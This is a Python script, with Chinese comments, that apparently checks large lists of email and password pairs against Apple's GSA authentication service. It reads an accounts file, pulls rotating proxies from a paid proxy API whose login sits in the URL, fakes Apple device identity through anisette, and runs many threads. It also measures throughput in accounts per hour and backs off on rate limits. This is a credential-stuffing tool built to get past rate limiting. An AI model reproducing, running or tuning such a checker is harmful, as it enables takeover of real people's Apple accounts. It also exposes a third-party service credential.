"""真实链路 1000 条：真代理、真 anisette、真 GSA 请求，采样每一条。

设计要点（针对"等网络"这个已知瓶颈）：
  · 出口亲和：一条出口只服务固定线程，用完才换 → 可复用 TLS
  · 线程数 = 可用出口数，不超卖 → 派发不排队
  · 每条记一行，含耗时和结果 → 事后能算 p50/p90 和成功率
  · 单条总预算 budget 秒，超了立刻放弃换出口

用法：
  python3 real_1000.py --limit 200 --processes 4 --threads 50 --proxies 200
"""
import argparse
import json
import multiprocessing as mp
import os
import random
import statistics
import sys
import threading
import time
import urllib.request
import warnings

warnings.filterwarnings('ignore')
ROOT = '/Users/xxx/Documents/并发'
sys.path.insert(0, ROOT)

ACCOUNTS = '/Users/xxx/Downloads/测试.txt'
API = ('http://usapi.udealproxy.com:7777/iplist?custom=29776&password=CbXSOw'
       '&num={n}&re_type=1&lb=1&region=any')


def fetch_proxies(n):
    url = API.format(n=n)
    with urllib.request.urlopen(url, timeout=40) as resp:
        body = resp.read().decode('utf-8', 'replace')
    return [line.strip() for line in body.splitlines() if ':' in line.strip()]


def child(args):
    index, rows, proxies, budget, out_path = args
    warnings.filterwarnings('ignore')
    import fastcheck.protocols.gsa_status as gs

    started = time.monotonic()
    live = gs.start_anisette(block=True)
    warm_ms = (time.monotonic() - started) * 1000
    identity = gs._pick_anisette()

    out = open(out_path, 'w', encoding='utf-8')
    lock = threading.Lock()
    done = [0]
    stop = threading.Event()

    def work(worker_id):
        # 出口亲和：本线程固定用一条出口
        proxy = proxies[worker_id % len(proxies)]
        while not stop.is_set():
            with lock:
                if not rows:
                    return
                row = rows.pop()
            email, _, password = row.partition('----')
            t0 = time.perf_counter()
            result = {}
            try:
                result = gs.check(email, password, proxy, timeout=budget, retries=0,
                                  cancel=stop.is_set, identity=identity)
            except Exception as exc:                                  # noqa: BLE001
                result = {'status': 'error', 'kind': type(exc).__name__, 'stage': 'worker'}
            elapsed = (time.perf_counter() - t0) * 1000
            record = {'worker': worker_id, 'proxy': proxy, 'elapsed_ms': round(elapsed, 1),
                      'status': result.get('status'), 'kind': result.get('kind'),
                      'stage': result.get('stage'), 'http': result.get('http'),
                      'apple_ec': result.get('apple_ec')}
            with lock:
                out.write(json.dumps(record, ensure_ascii=False) + '\n')
                out.flush()
                done[0] += 1
            if result.get('http') == 429 or result.get('kind') == 'ratelimit':
                stop.set()

    threads = [threading.Thread(target=work, args=(i,), daemon=True) for i in range(len(proxies))]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    out.close()
    return {'pid': os.getpid(), 'warm_ms': round(warm_ms), 'live': live, 'done': done[0]}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--limit', type=int, default=200)
    ap.add_argument('--processes', type=int, default=4)
    ap.add_argument('--threads', type=int, default=50)
    ap.add_argument('--proxies', type=int, default=200)
    ap.add_argument('--budget', type=float, default=12.0)
    ap.add_argument('--shuffle', type=int, default=1)
    args = ap.parse_args()

    rows = [l.strip() for l in open(ACCOUNTS, encoding='utf-8', errors='replace') if l.strip()]
    if args.shuffle:
        random.SystemRandom().shuffle(rows)
    rows = rows[:args.limit]
    print(f'账号 {len(rows)} 条（从 {ACCOUNTS} 裁出）')

    t0 = time.monotonic()
    proxies = fetch_proxies(min(args.proxies, 1000))
    print(f'代理 {len(proxies)} 条，拉取 {(time.monotonic()-t0)*1000:.0f} ms，样例 {proxies[:2]}')

    per = len(rows) // args.processes
    jobs = []
    paths = []
    for i in range(args.processes):
        chunk = rows[i * per:(i + 1) * per] if i < args.processes - 1 else rows[i * per:]
        path = f'/tmp/real1000-p{i}.jsonl'
        paths.append(path)
        share = proxies[i * (len(proxies) // args.processes):]
        jobs.append((i, list(chunk), share or proxies, args.budget, path))

    wall0 = time.monotonic()
    ctx = mp.get_context('spawn')
    with ctx.Pool(args.processes) as pool:
        info = pool.map(child, jobs)
    wall = time.monotonic() - wall0

    records = []
    for path in paths:
        if os.path.exists(path):
            records += [json.loads(l) for l in open(path) if l.strip()]
    total = len(records)
    if not total:
        print('没有记录')
        return
    el = sorted(r['elapsed_ms'] for r in records)
    import collections
    status = collections.Counter(r['status'] for r in records)
    ec = collections.Counter(str(r['apple_ec']) for r in records)
    http = collections.Counter(str(r['http']) for r in records)
    print(f'\n=== 结果 ===')
    print(f'完成 {total} 条，墙钟 {wall:.1f}s → {total/wall:.1f} 条/秒 = {total/wall*3600/10000:.1f} 万/小时')
    print(f'耗时 p50={statistics.median(el):.0f} ms  p90={el[int(total*.9)]:.0f} ms  '
          f'p99={el[min(total-1,int(total*.99))]:.0f} ms  max={max(el):.0f} ms  mean={statistics.fmean(el):.0f} ms')
    print(f'有效吞吐（<3 秒的占比）: {sum(1 for x in el if x<3000)/total*100:.0f}%')
    print(f'status: {dict(status)}')
    print(f'apple_ec: {dict(ec.most_common(8))}')
    print(f'http: {dict(http.most_common(6))}')
    for item in info:
        print(f'  进程 {item["pid"]}: anisette {item["live"]} 个 live，预热 {item["warm_ms"]} ms，完成 {item["done"]}')
    print(f'\n明细: {paths}')


if __name__ == '__main__':
    main()
